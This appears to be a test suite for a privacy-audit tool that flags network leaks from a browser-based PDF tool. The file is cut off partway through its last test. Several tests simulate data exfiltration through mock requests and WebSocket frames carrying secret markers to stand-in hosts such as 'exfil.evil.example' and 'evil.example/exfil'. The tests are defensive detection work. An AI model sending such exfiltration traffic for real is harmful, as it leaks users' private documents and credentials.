import test from 'node:test';
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import {
  createZeroUploadGuard,
  findMarkerHits,
  normalizeMarkers,
  normalizeTelemetryRules,
  validateTelemetryPayload,
} from '../src/index.mjs';
import {
  parseCliArgs,
  formatHelp,
  runCli,
  isPrivateIp,
  isPrivateOrLocalHost,
} from '../src/cli.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const PKG_ROOT = path.resolve(__dirname, '..');

class MockContext extends EventEmitter {
  constructor(initialPages = []) {
    super();
    this._pages = [...initialPages];
  }
  pages() {
    return [...this._pages];
  }
  addPage(page) {
    this._pages.push(page);
    this.emit('page', page);
    return page;
  }
}

class MockPage extends EventEmitter {
  constructor(currentUrl = 'https://origamitools.com/pdf-true-redact-xray/', ctx = null) {
    super();
    this._url = currentUrl;
    this._ctx = ctx;
  }
  url() {
    return this._url;
  }
  context() {
    return this._ctx;
  }
}

function mockRequest({
  method = 'GET',
  url,
  headers = {},
  allHeaders = null,
  allHeadersFn = null,
  omitAllHeaders = false,
  body = null,
}) {
  const buf =
    body == null
      ? null
      : Buffer.isBuffer(body)
        ? body
        : Buffer.from(typeof body === 'string' ? body : JSON.stringify(body), 'utf8');
  return {
    method: () => method,
    url: () => url,
    headers: () => headers,
    ...(omitAllHeaders
      ? {}
      : allHeadersFn
        ? { allHeaders: allHeadersFn }
        : { allHeaders: async () => allHeaders ?? headers }),
    postDataBuffer: () => buf,
    postData: () => (buf ? buf.toString('utf8') : null),
  };
}

class MockWebSocket extends EventEmitter {
  constructor(wsUrl, opts = {}) {
    super();
    this._url = wsUrl;
    if (opts.headers) this.headers = () => opts.headers;
    if (opts.allHeaders) this.allHeaders = async () => opts.allHeaders;
    if (opts.request) this.request = () => opts.request;
  }
  url() {
    return this._url;
  }
}

test('catches GET query-string secret marker leak (plain, URL-encoded, base64)', () => {
  const page = new MockPage('https://origamitools.com/pdf-true-redact-xray/');
  const guard = createZeroUploadGuard(page, {
    markers: {
      filename: 'SECRET_MARKER_FILE.pdf',
      content: 'TOP_SECRET_BODY_42',
      password: 'MY_VAULT_PASSWORD!',
    },
  });

  // 1. Plain query leak
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/pixel?q=SECRET_MARKER_FILE.pdf',
    })
  );

  // 2. URL-encoded query leak
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: `https://origamitools.com/search?p=${encodeURIComponent('MY_VAULT_PASSWORD!')}`,
    })
  );

  // 3. Base64-encoded query leak
  const b64 = Buffer.from('TOP_SECRET_BODY_42', 'utf8').toString('base64');
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: `https://origamitools.com/beacon?d=${b64}`,
    })
  );

  const violations = guard.getViolations();
  assert.equal(violations.length, 3);
  assert.equal(violations[0].type, 'secret-marker-leak');
  assert.equal(violations[0].method, 'GET');
  assert.equal(violations[0].surface, 'url-query');
  assert.equal(violations[0].marker, 'SECRET_MARKER_FILE.pdf');
  assert.equal(violations[1].marker, 'MY_VAULT_PASSWORD!');
  assert.equal(violations[2].marker, 'TOP_SECRET_BODY_42');
  assert.equal(violations[2].encoding, 'base64');
  assert.throws(() => guard.assertZeroUploads(), /Zero-upload privacy violation/);
  guard.detach();
});

test('catches HEAD header secret marker leak', () => {
  const page = new MockPage('https://origamitools.com/');
  const guard = createZeroUploadGuard(page, {
    markers: ['SECRET_HEADER_TOKEN_77'],
  });

  page.emit(
    'request',
    mockRequest({
      method: 'HEAD',
      url: 'https://origamitools.com/health',
      headers: {
        'x-file-hint': 'prefix-SECRET_HEADER_TOKEN_77-suffix',
      },
    })
  );

  const violations = guard.getViolations();
  assert.equal(violations.length, 1);
  assert.equal(violations[0].type, 'secret-marker-leak');
  assert.equal(violations[0].method, 'HEAD');
  assert.equal(violations[0].surface, 'header:x-file-hint');
  guard.detach();
});

test('catches POST body leak and WebSocket payload/handshake leak', () => {
  const page = new MockPage('https://origamitools.com/');
  const guard = createZeroUploadGuard(page, {
    allowedTelemetry: [
      {
        origin: 'https://origamitools.com',
        pathname: '/api/events',
        allowedFields: ['event', 'tool'],
      },
    ],
    allowedWebSocketOrigins: ['https://origamitools.com'],
    markers: ['SECRET_DOC_PAYLOAD_99', 'SECRET_WS_FRAME_88'],
  });

  // POST body leak even on an allowlisted telemetry endpoint
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      body: { event: 'done', tool: 'SECRET_DOC_PAYLOAD_99' },
    })
  );

  // WebSocket frame leak on an allowlisted WS origin
  const ws = new MockWebSocket('wss://origamitools.com/ws/signal');
  page.emit('websocket', ws);
  ws.emit('framesent', { payload: JSON.stringify({ chunk: 'SECRET_WS_FRAME_88' }) });

  // WebSocket binary/base64 frame leak
  ws.emit('framesent', {
    payload: Buffer.from('binary-SECRET_DOC_PAYLOAD_99', 'utf8').toString('base64'),
  });

  const violations = guard.getViolations();
  assert.equal(violations.length, 3);
  assert.equal(violations[0].type, 'secret-marker-leak');
  assert.equal(violations[0].surface, 'request-body');
  assert.equal(violations[1].type, 'websocket-marker-leak');
  assert.equal(violations[1].surface, 'websocket-framesent');
  assert.equal(violations[1].marker, 'SECRET_WS_FRAME_88');
  assert.equal(violations[2].type, 'websocket-marker-leak');
  assert.equal(violations[2].marker, 'SECRET_DOC_PAYLOAD_99');
  // Standard WS without headers API explicitly discloses wsHandshakeHeadersChecked === false
  assert.equal(guard.getSummary().wsHandshakeHeadersChecked, false);
  guard.detach();
});

test('catches unauthorized third-party origins and rejects pathname-only telemetry spoofing', () => {
  const page = new MockPage('https://origamitools.com/');
  const guard = createZeroUploadGuard(page, {
    allowedTelemetry: [
      {
        origin: 'https://origamitools.com',
        pathname: '/api/events',
        allowedFields: ['event', 'tool'],
      },
    ],
  });

  // Third-party GET tracker
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://tracker.evil.example/collect?v=1',
    })
  );

  // Third-party POST trying to reuse the allowlisted /api/events pathname
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://evil.example/api/events',
      body: { event: 'run', tool: 'pdf-redact' },
    })
  );

  // Unauthorized WebSocket origin
  const evilWs = new MockWebSocket('wss://exfil.evil.example/stream');
  page.emit('websocket', evilWs);
  evilWs.emit('framesent', { payload: 'hello' });

  const violations = guard.getViolations();
  assert.equal(violations.length, 4);
  assert.equal(violations[0].type, 'unauthorized-origin');
  assert.equal(violations[0].origin, 'https://tracker.evil.example');
  assert.equal(violations[1].type, 'unauthorized-origin');
  assert.equal(violations[1].origin, 'https://evil.example');
  assert.equal(violations[2].type, 'unauthorized-websocket-origin');
  assert.equal(violations[3].type, 'unauthorized-websocket-frame');
  guard.detach();
});

test('enforces telemetry flat schema, size limit, cookieless headers, query limits/keys, and read-only body rejection', () => {
  const page = new MockPage('https://origamitools.com/');
  const guard = createZeroUploadGuard(page, {
    maxGetQueryBytes: 64,
    allowedTelemetry: [
      {
        origin: 'https://origamitools.com',
        pathname: '/api/events',
        methods: ['POST', 'GET'],
        maxBytes: 256,
        allowedFields: ['event', 'tool', 'duration_ms'],
      },
      {
        origin: 'https://origamitools.com',
        pathname: '/api/ping',
        methods: ['GET'],
        allowedQueryKeys: ['v'],
      },
    ],
  });

  // 1. Disallowed extra key
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      body: { event: 'run', tool: 'redact', filename: 'invoice.pdf' },
    })
  );

  // 2. Nested object disallowed
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      body: { event: 'run', tool: { nested: true } },
    })
  );

  // 3. Cookie header disallowed on cookieless telemetry
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      headers: { Cookie: 'session=abc' },
      body: { event: 'run', tool: 'redact', duration_ms: 12 },
    })
  );

  // 4. Oversized payload
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      body: { event: 'x'.repeat(300), tool: 'redact' },
    })
  );

  // 5. Query parameters rejected on telemetry route without allowedQueryKeys
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events?sneaky=1',
      body: { event: 'run', tool: 'redact' },
    })
  );

  // 6. Oversized query on allowlisted telemetry URL caught BEFORE allowlist early return
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: `https://origamitools.com/api/ping?v=${'a'.repeat(80)}`,
    })
  );

  // 7. Non-empty body on GET to allowlisted telemetry URL rejected
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/api/ping?v=1',
      body: 'smuggled-get-body',
    })
  );

  // 8. Disallowed query key on allowlisted telemetry URL rejected
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/api/ping?v=1&extra=bad',
    })
  );

  // 9. Clean GET to allowlisted telemetry URL with allowed query key passes with 0 added violations
  const beforeClean = guard.getViolations().length;
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/api/ping?v=1',
    })
  );
  assert.equal(guard.getViolations().length, beforeClean);

  const types = guard.getViolations().map((v) => v.type);
  assert.deepEqual(types, [
    'telemetry-schema-violation',
    'telemetry-schema-violation',
    'telemetry-cookie-leak',
    'telemetry-oversized',
    'telemetry-query-violation',
    'oversized-query',
    'unauthorized-upload',
    'telemetry-query-violation',
  ]);
  guard.detach();
});

test('rejects disallowed HTTP methods on matched same-origin telemetry routes without falling through to static GET/HEAD', () => {
  const page = new MockPage('https://origamitools.com/');
  const guard = createZeroUploadGuard(page, {
    allowedOrigins: ['https://origamitools.com'],
    allowedTelemetry: [
      {
        origin: 'https://origamitools.com',
        pathname: '/api/events',
        methods: ['POST'],
        allowedFields: ['event', 'tool'],
      },
    ],
  });

  // GET, HEAD, and OPTIONS on a POST-only same-origin telemetry route MUST be rejected
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/api/events',
    })
  );
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/api/events?leak=abc',
    })
  );
  page.emit(
    'request',
    mockRequest({
      method: 'HEAD',
      url: 'https://origamitools.com/api/events',
    })
  );
  page.emit(
    'request',
    mockRequest({
      method: 'OPTIONS',
      url: 'https://origamitools.com/api/events',
    })
  );

  const violations = guard.getViolations();
  assert.equal(violations.length, 4);
  assert.deepEqual(
    violations.map((v) => `${v.method}:${v.type}`),
    [
      'GET:telemetry-method-violation',
      'GET:telemetry-method-violation',
      'HEAD:telemetry-method-violation',
      'OPTIONS:telemetry-method-violation',
    ]
  );
  assert.throws(() => guard.assertZeroUploads(), /telemetry-method-violation/);
  guard.detach();
});

test('passes cleanly on allowlisted cookieless telemetry and same-origin static assets across success, error, and cancel phases', async () => {
  const page = new MockPage('https://origamitools.com/pdf-true-redact-xray/');
  const guard = createZeroUploadGuard(page, {
    allowedOrigins: ['https://origamitools.com'],
    allowedTelemetry: [
      {
        origin: 'https://origamitools.com',
        pathname: '/api/events',
        methods: ['POST'],
        maxBytes: 4096,
        requireCookieless: true,
        allowedFields: ['event', 'tool', 'locale', 'duration_ms'],
      },
    ],
    markers: {
      filename: 'PRIVATE_TAX_RETURN.pdf',
      content: 'SSN-999-00-1234',
      password: 'ULTRA_SECRET_PASSWORD',
    },
  });

  await guard.withPhase('success', async () => {
    page.emit(
      'request',
      mockRequest({
        method: 'GET',
        url: 'https://origamitools.com/_astro/app.abc123.js',
      })
    );
    page.emit(
      'request',
      mockRequest({
        method: 'POST',
        url: 'https://origamitools.com/api/events',
        headers: { 'content-type': 'application/json' },
        body: {
          event: 'tool_complete',
          tool: 'pdf-true-redact-xray',
          locale: 'en',
          duration_ms: 142,
        },
      })
    );
  });

  await guard.withPhase('error', async () => {
    page.emit(
      'request',
      mockRequest({
        method: 'POST',
        url: 'https://origamitools.com/api/events',
        headers: { 'content-type': 'application/json' },
        body: {
          event: 'tool_error',
          tool: 'pdf-true-redact-xray',
          locale: 'en',
          duration_ms: 9,
        },
      })
    );
  });

  await guard.withPhase('cancel', async () => {
    const req = mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/wasm/pdf.worker.mjs',
    });
    page.emit('request', req);
    page.emit('requestfailed', {
      ...req,
      failure: () => ({ errorText: 'net::ERR_ABORTED' }),
    });
  });

  assert.doesNotThrow(() => guard.assertZeroUploads());
  await guard.assertZeroUploadsAsync();
  const summary = guard.getSummary();
  assert.equal(summary.ok, true);
  assert.equal(summary.coverageComplete, true);
  assert.equal(summary.pendingChecks, 0);
  assert.deepEqual(summary.incompleteCoverage, []);
  assert.equal(summary.violationCount, 0);
  assert.deepEqual(summary.phasesObserved, ['success', 'error', 'cancel']);
  guard.detach();
});

test('tags leaks occurring during error and cancel flows with their phase', async () => {
  const page = new MockPage('https://origamitools.com/');
  const guard = createZeroUploadGuard(page, {
    markers: ['CANCEL_FLOW_SECRET'],
  });

  await guard.withPhase('cancel', async () => {
    const req = mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/abort?doc=CANCEL_FLOW_SECRET',
    });
    page.emit('request', req);
    page.emit('requestfailed', {
      ...req,
      failure: () => ({ errorText: 'net::ERR_ABORTED' }),
    });
  });

  const violations = guard.getViolations();
  assert.equal(violations.length, 1);
  assert.equal(violations[0].phase, 'cancel');
  assert.equal(violations[0].type, 'secret-marker-leak');
  guard.detach();
});

test('fails closed on unavailable req.allHeaders() and unflushed pending async checks', async () => {
  // 1. Rejecting allHeaders() marks coverageComplete: false and fails assertZeroUploads/Async
  const page1 = new MockPage('https://origamitools.com/');
  const guard1 = createZeroUploadGuard(page1, {
    markers: ['SECRET_X'],
  });

  page1.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/asset.js',
      allHeadersFn: async () => {
        throw new Error('Target page, context or browser has been closed');
      },
    })
  );

  await guard1.flush();
  const summary1 = guard1.getSummary();
  assert.equal(summary1.ok, false);
  assert.equal(summary1.coverageComplete, false);
  assert.equal(summary1.incompleteCoverage.length, 1);
  assert.match(summary1.incompleteCoverage[0], /allHeaders\(\) unavailable/);
  assert.throws(() => guard1.assertZeroUploads(), /incomplete coverage/);
  await assert.rejects(() => guard1.assertZeroUploadsAsync(), /incomplete coverage/);
  guard1.detach();

  // 2. Unflushed pending allHeaders() fails sync assertZeroUploads() until flushed / assertZeroUploadsAsync()
  const page2 = new MockPage('https://origamitools.com/');
  const guard2 = createZeroUploadGuard(page2, {
    markers: ['SECRET_Y'],
  });
  let resolveHeaders;
  page2.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/app.js',
      allHeadersFn: () =>
        new Promise((resolve) => {
          resolveHeaders = resolve;
        }),
    })
  );

  assert.equal(guard2.getSummary().pendingChecks, 1);
  assert.equal(guard2.getSummary().coverageComplete, false);
  assert.equal(guard2.getSummary().ok, false);
  assert.throws(() => guard2.assertZeroUploads(), /pending async header check/);

  const asyncAssertion = guard2.assertZeroUploadsAsync();
  resolveHeaders({ 'cache-control': 'no-store' });
  await asyncAssertion;
  assert.equal(guard2.getSummary().ok, true);
  assert.equal(guard2.getSummary().coverageComplete, true);
  guard2.detach();

  // 3. Request adapter providing NEITHER headers() NOR allHeaders() fails closed via incompleteCoverage
  const page3 = new MockPage('https://origamitools.com/');
  const guard3 = createZeroUploadGuard(page3, { markers: ['SECRET_Z'] });
  page3.emit('request', {
    method: () => 'GET',
    url: () => 'https://origamitools.com/app.js',
  });
  const summary3 = guard3.getSummary();
  assert.equal(summary3.ok, false);
  assert.equal(summary3.coverageComplete, false);
  assert.equal(summary3.incompleteCoverage.length, 1);
  assert.match(summary3.incompleteCoverage[0], /request-allHeaders-unavailable/);
  assert.throws(() => guard3.assertZeroUploads(), /incomplete coverage/);
  guard3.detach();

  // 4. Sync-only headers() adapter (no allHeaders()) still scans headers() for leaks AND fails closed on coverage
  const page4 = new MockPage('https://origamitools.com/');
  const guard4 = createZeroUploadGuard(page4, { markers: ['SYNC_ONLY_SECRET'] });
  page4.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/clean.js',
      headers: { accept: '*/*' },
      omitAllHeaders: true,
    })
  );
  const summary4Clean = guard4.getSummary();
  assert.equal(summary4Clean.violationCount, 0);
  assert.equal(summary4Clean.coverageComplete, false);
  assert.equal(summary4Clean.ok, false);
  assert.equal(summary4Clean.incompleteCoverage.length, 1);
  assert.match(summary4Clean.incompleteCoverage[0], /request-allHeaders-unavailable/);
  assert.throws(() => guard4.assertZeroUploads(), /incomplete coverage/);
  await assert.rejects(() => guard4.assertZeroUploadsAsync(), /incomplete coverage/);

  // Visible leak in sync-only headers() is still caught as a violation
  page4.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/leak.js',
      headers: { 'x-leak': 'SYNC_ONLY_SECRET' },
      omitAllHeaders: true,
    })
  );
  assert.equal(
    guard4
      .getViolations()
      .some((v) => v.type === 'secret-marker-leak' && v.surface === 'header:x-leak'),
    true
  );
  guard4.detach();
});

test('fails closed when an allowlisted WebSocket opens without observable handshake headers, and passes when CDP/Upgrade headers are inspected', async () => {
  // 1. Allowlisted WS with 0 violations but unobservable handshake headers -> fail closed!
  const page1 = new MockPage('https://origamitools.com/');
  const guard1 = createZeroUploadGuard(page1, {
    allowedWebSocketOrigins: ['https://origamitools.com'],
    markers: ['WS_SECRET_42'],
  });

  const blindWs = new MockWebSocket('wss://origamitools.com/ws/clean');
  page1.emit('websocket', blindWs);
  blindWs.emit('framesent', { payload: '{"ok":true}' });

  const summary1 = guard1.getSummary();
  assert.equal(summary1.violationCount, 0);
  assert.equal(summary1.wsHandshakeHeadersChecked, false);
  assert.equal(summary1.coverageComplete, false);
  assert.equal(summary1.ok, false);
  assert.equal(summary1.incompleteCoverage.length, 1);
  assert.match(summary1.incompleteCoverage[0], /WebSocket handshake headers were not observable/);
  assert.throws(() => guard1.assertZeroUploads(), /incomplete coverage/);
  await assert.rejects(() => guard1.assertZeroUploadsAsync(), /incomplete coverage/);
  guard1.detach();

  // 2. Allowlisted WS with CDP Network.webSocketWillSendHandshakeRequest -> inspected & passes when clean, catches secret when leaking
  const cdpSession = new EventEmitter();
  cdpSession.send = async () => {};
  cdpSession.detach = async () => {};

  const ctx = new MockContext();
  ctx.newCDPSession = async () => cdpSession;
  const page2 = new MockPage('https://origamitools.com/', ctx);
  ctx._pages.push(page2);

  const guard2 = createZeroUploadGuard(page2, {
    allowedWebSocketOrigins: ['https://origamitools.com'],
    markers: ['CDP_WS_SECRET_99'],
  });
  // Allow async newCDPSession hook microtask to attach
  await new Promise((r) => setImmediate(r));

  cdpSession.emit('Network.webSocketCreated', {
    requestId: 'req-1',
    url: 'wss://origamitools.com/ws/clean',
  });
  cdpSession.emit('Network.webSocketWillSendHandshakeRequest', {
    requestId: 'req-1',
    request: { headers: { Origin: 'https://origamitools.com' } },
  });
  page2.emit('websocket', new MockWebSocket('wss://origamitools.com/ws/clean'));

  await guard2.assertZeroUploadsAsync();
  const cleanSummary = guard2.getSummary();
  assert.equal(cleanSummary.ok, true);
  assert.equal(cleanSummary.coverageComplete, true);
  assert.equal(cleanSummary.wsHandshakeHeadersChecked, true);
  assert.equal(cleanSummary.observedWsCount, 1);
  assert.equal(cleanSummary.inspectedWsHandshakeCount, 1);

  // Reconnect / second WS to the SAME URL without a second fresh handshake MUST fail closed (no cache reuse!)
  page2.emit('websocket', new MockWebSocket('wss://origamitools.com/ws/clean'));
  const reconnectSummary = guard2.getSummary();
  assert.equal(reconnectSummary.observedWsCount, 2);
  assert.equal(reconnectSummary.inspectedWsHandshakeCount, 1);
  assert.equal(reconnectSummary.wsHandshakeHeadersChecked, false);
  assert.equal(reconnectSummary.coverageComplete, false);
  assert.equal(reconnectSummary.ok, false);
  assert.equal(reconnectSummary.incompleteCoverage.length, 1);
  assert.throws(() => guard2.assertZeroUploads(), /incomplete coverage/);
  await assert.rejects(() => guard2.assertZeroUploadsAsync(), /incomplete coverage/);

  // Providing a fresh second CDP handshake resolves the waiting reconnect cleanly
  cdpSession.emit('Network.webSocketCreated', {
    requestId: 'req-1b',
    url: 'wss://origamitools.com/ws/clean',
  });
  cdpSession.emit('Network.webSocketWillSendHandshakeRequest', {
    requestId: 'req-1b',
    request: { headers: { Origin: 'https://origamitools.com' } },
  });
  await guard2.assertZeroUploadsAsync();
  const resolvedSummary = guard2.getSummary();
  assert.equal(resolvedSummary.observedWsCount, 2);
  assert.equal(resolvedSummary.inspectedWsHandshakeCount, 2);
  assert.equal(resolvedSummary.wsHandshakeHeadersChecked, true);
  assert.equal(resolvedSummary.coverageComplete, true);
  assert.equal(resolvedSummary.ok, true);

  // Leaking secret in CDP handshake header is caught (and not duplicated)
  cdpSession.emit('Network.webSocketCreated', {
    requestId: 'req-2',
    url: 'wss://origamitools.com/ws/leak',
  });
  cdpSession.emit('Network.webSocketWillSendHandshakeRequest', {
    requestId: 'req-2',
    request: { headers: { 'X-Token': 'CDP_WS_SECRET_99' } },
  });
  page2.emit('websocket', new MockWebSocket('wss://origamitools.com/ws/leak'));
  const leakMatches = guard2
    .getViolations()
    .filter(
      (v) =>
        v.type === 'websocket-marker-leak' &&
        v.surface === 'websocket-handshake-header:x-token' &&
        v.marker === 'CDP_WS_SECRET_99'
    );
  assert.equal(leakMatches.length, 1);
  guard2.detach();

  // 3. When CDP queues a handshake AND the first socket also exposes direct headers,
  //    the direct-header socket consumes its matching CDP record so a blind same-URL reconnect fails closed.
  const cdpSession3 = new EventEmitter();
  cdpSession3.send = async () => {};
  cdpSession3.detach = async () => {};
  const ctx3 = new MockContext();
  ctx3.newCDPSession = async () => cdpSession3;
  const page3 = new MockPage('https://origamitools.com/', ctx3);
  ctx3._pages.push(page3);
  const guard3 = createZeroUploadGuard(page3, {
    allowedWebSocketOrigins: ['https://origamitools.com'],
    markers: ['WS_RECONNECT_SECRET'],
  });
  await new Promise((r) => setImmediate(r));

  cdpSession3.emit('Network.webSocketCreated', {
    requestId: 'req-direct-1',
    url: 'wss://origamitools.com/ws/shared',
  });
  cdpSession3.emit('Network.webSocketWillSendHandshakeRequest', {
    requestId: 'req-direct-1',
    request: { headers: { Origin: 'https://origamitools.com' } },
  });
  // First socket exposes direct headers AND matches the queued CDP handshake
  page3.emit(
    'websocket',
    new MockWebSocket('wss://origamitools.com/ws/shared', {
      request: {
        allHeaders: async () => ({ origin: 'https://origamitools.com' }),
      },
    })
  );
  await guard3.assertZeroUploadsAsync();
  assert.equal(guard3.getSummary().observedWsCount, 1);
  assert.equal(guard3.getSummary().inspectedWsHandshakeCount, 1);

  // Second socket reconnects to the exact same URL with NO fresh CDP handshake and NO direct headers
  page3.emit('websocket', new MockWebSocket('wss://origamitools.com/ws/shared'));
  const reconnect3 = guard3.getSummary();
  assert.equal(reconnect3.observedWsCount, 2);
  assert.equal(reconnect3.inspectedWsHandshakeCount, 1);
  assert.equal(reconnect3.wsHandshakeHeadersChecked, false);
  assert.equal(reconnect3.coverageComplete, false);
  assert.equal(reconnect3.ok, false);
  assert.throws(() => guard3.assertZeroUploads(), /incomplete coverage/);
  await assert.rejects(() => guard3.assertZeroUploadsAsync(), /incomplete coverage/);
  guard3.detach();
});

test('covers WebSockets across existing and popup child pages in BrowserContext and inspects exposed handshake headers', async () => {
  const ctx = new MockContext();
  const mainPage = new MockPage('https://origamitools.com/', ctx);
  const existingSibling = new MockPage('https://origamitools.com/other', ctx);
  ctx._pages.push(mainPage, existingSibling);

  const guard = createZeroUploadGuard(mainPage, {
    allowedWebSocketOrigins: ['https://origamitools.com'],
    markers: ['HANDSHAKE_SECRET_777', 'POPUP_WS_SECRET_888'],
  });

  // 1. Existing sibling page WebSocket with exposed handshake headers containing secret marker
  const siblingWs = new MockWebSocket('wss://origamitools.com/ws/peer', {
    request: {
      headers: () => ({ 'x-ws-token': 'prefix-HANDSHAKE_SECRET_777' }),
      allHeaders: async () => ({
        'x-ws-token': 'prefix-HANDSHAKE_SECRET_777',
        cookie: 'sid=clean',
      }),
    },
  });
  existingSibling.emit('websocket', siblingWs);

  // 2. Newly opened popup page WebSocket to unauthorized origin + frame marker leak
  const popupPage = ctx.addPage(new MockPage('https://origamitools.com/popup', ctx));
  const popupWs = new MockWebSocket('wss://evil.example/exfil', {
    headers: { origin: 'https://origamitools.com' },
  });
  popupPage.emit('websocket', popupWs);
  popupWs.emit('framesent', { payload: 'POPUP_WS_SECRET_888' });

  await guard.flush();
  const summary = guard.getSummary();
  assert.equal(summary.ok, false);
  assert.equal(summary.wsHandshakeHeadersChecked, true);
  assert.equal(
    summary.violations.some(
      (v) =>
        v.type === 'websocket-marker-leak' &&
        v.surface === 'websocket-handshake-header:x-ws-token' &&
        v.marker === 'HANDSHAKE_SECRET_777'
    ),
    true
  );
  assert.equal(
    summary.violations.some(
      (v) => v.type === 'unauthorized-websocket-origin' && v.origin === 'https://evil.example'
    ),
    true
  );
  assert.equal(
    summary.violations.some(
      (v) => v.type === 'websocket-marker-leak' && v.marker === 'POPUP_WS_SECRET_888'
    ),
    true
  );

  // 3. detach() removes context 'page' and all child-page 'websocket' listeners
  const countBeforeDetach = guard.getSummary().eventCount;
  guard.detach();
  popupPage.emit('websocket', new MockWebSocket('wss://after-detach.example/ws'));
  const laterPopup = ctx.addPage(new MockPage('https://origamitools.com/later', ctx));
  laterPopup.emit('websocket', new MockWebSocket('wss://after-detach2.example/ws'));
  assert.equal(guard.getSummary().eventCount, countBeforeDetach);
});

test('CLI --help exits 0, parseCliArgs validates flags, and runCli enforces HTTP status + sandbox default', async () => {
  const cliPath = path.join(PKG_ROOT, 'src', 'cli.mjs');
  const stdout = execFileSync(process.execPath, [cliPath, '--help'], {
    encoding: 'utf8',
  });
  assert.match(stdout, /@origamitools\/privacy-audit/);
  assert.match(stdout, /--url/);
  assert.match(stdout, /--marker/);
  assert.match(stdout, /--allow-telemetry-origin/);
  assert.match(stdout, /--allow-telemetry-route/);
  assert.match(stdout, /--no-sandbox/);
  assert.match(stdout, /--json/);
  assert.equal(stdout, formatHelp());

  // Pathname-only route without --allow-telemetry-origin MUST fail
  assert.throws(
    () =>
      parseCliArgs([
        '--url',
        'https://origamitools.com/',
        '--allow-telemetry-route',
        '/api/events',
      ]),
    /requires at least one --allow-telemetry-origin/
  );

  // Paired origin + route + fields succeeds; noSandbox defaults to false
  const parsed = parseCliArgs([
    '--url',
    'https://origamitools.com/',
    '--marker',
    'SECRET_A',
    '--allow-telemetry-origin',
    'https://origamitools.com',
    '--allow-telemetry-route',
    '/api/events:event,tool',
    '--json',
  ]);
  assert.equal(parsed.url, 'https://origamitools.com/');
  assert.equal(parsed.noSandbox, false);
  assert.deepEqual(parsed.markers, ['SECRET_A']);
  assert.deepEqual(parsed.allowedTelemetry, [
    {
      origin: 'https://origamitools.com',
      pathname: '/api/events',
      allowedFields: ['event', 'tool'],
    },
  ]);
  assert.equal(parsed.json, true);

  // runCli uses chromiumSandbox: true by default and exits 2 on HTTP 404/500
  const launchCalls = [];
  const makeMockPlaywright = (gotoImpl, finalPageUrl = 'https://origamitools.com/') => ({
    chromium: {
      launch: async (opts) => {
        launchCalls.push(opts);
        return {
          newContext: async () => {
            const ctx = new MockContext();
            return {
              newPage: async () => {
                const p = new MockPage(finalPageUrl, ctx);
                p.goto = gotoImpl;
                p.waitForTimeout = async () => {};
                return p;
              },
            };
          },
          close: async () => {},
        };
      },
    },
  });

  const sink = { write: () => {} };

  // HTTP 200 clean page -> exitCode 0 with chromiumSandbox: true
  const okRes = await runCli(['--url', 'https://origamitools.com/', '--wait-ms', '0', '--json'], {
    playwright: makeMockPlaywright(async () => ({ status: () => 200 })),
    stdout: sink,
    stderr: sink,
  });
  assert.equal(okRes.exitCode, 0);
  assert.equal(okRes.summary.httpStatus, 200);
  assert.equal(okRes.summary.finalUrl, 'https://origamitools.com/');
  assert.equal(okRes.summary.ok, true);
  assert.equal(launchCalls[0].chromiumSandbox, true);

  // HTTP 404 error page -> exitCode 2, ok: false, includes httpStatus & finalUrl
  const err404Res = await runCli(
    ['--url', 'https://origamitools.com/missing', '--wait-ms', '0', '--no-sandbox', '--json'],
    {
      playwright: makeMockPlaywright(
        async () => ({ status: () => 404 }),
        'https://origamitools.com/missing'
      ),
      stdout: sink,
      stderr: sink,
    }
  );
  assert.equal(err404Res.exitCode, 2);
  assert.equal(err404Res.summary.httpStatus, 404);
  assert.equal(err404Res.summary.finalUrl, 'https://origamitools.com/missing');
  assert.equal(err404Res.summary.ok, false);
  assert.equal(launchCalls[1].chromiumSandbox, false);

  // Navigation rejection -> exitCode 2, ok: false
  const navFailRes = await runCli(['--url', 'https://origamitools.com/', '--wait-ms', '0', '--json'], {
    playwright: makeMockPlaywright(async () => {
      throw new Error('net::ERR_CONNECTION_REFUSED');
    }),
    stdout: sink,
    stderr: sink,
  });
  assert.equal(navFailRes.exitCode, 2);
  assert.equal(navFailRes.summary.ok, false);
  assert.equal(navFailRes.summary.navigationOk, false);
});

test('inspects async Playwright req.allHeaders() to catch omitted Cookie/Authorization violations and secret markers without duplicates', async () => {
  const page = new MockPage('https://origamitools.com/pdf-true-redact-xray/');
  const guard = createZeroUploadGuard(page, {
    allowedTelemetry: [
      {
        origin: 'https://origamitools.com',
        pathname: '/api/events',
        allowedFields: ['event', 'tool'],
        requireCookieless: true,
      },
    ],
    markers: ['SECRET_MARKER', 'SECRET_AUTH_TOKEN'],
  });

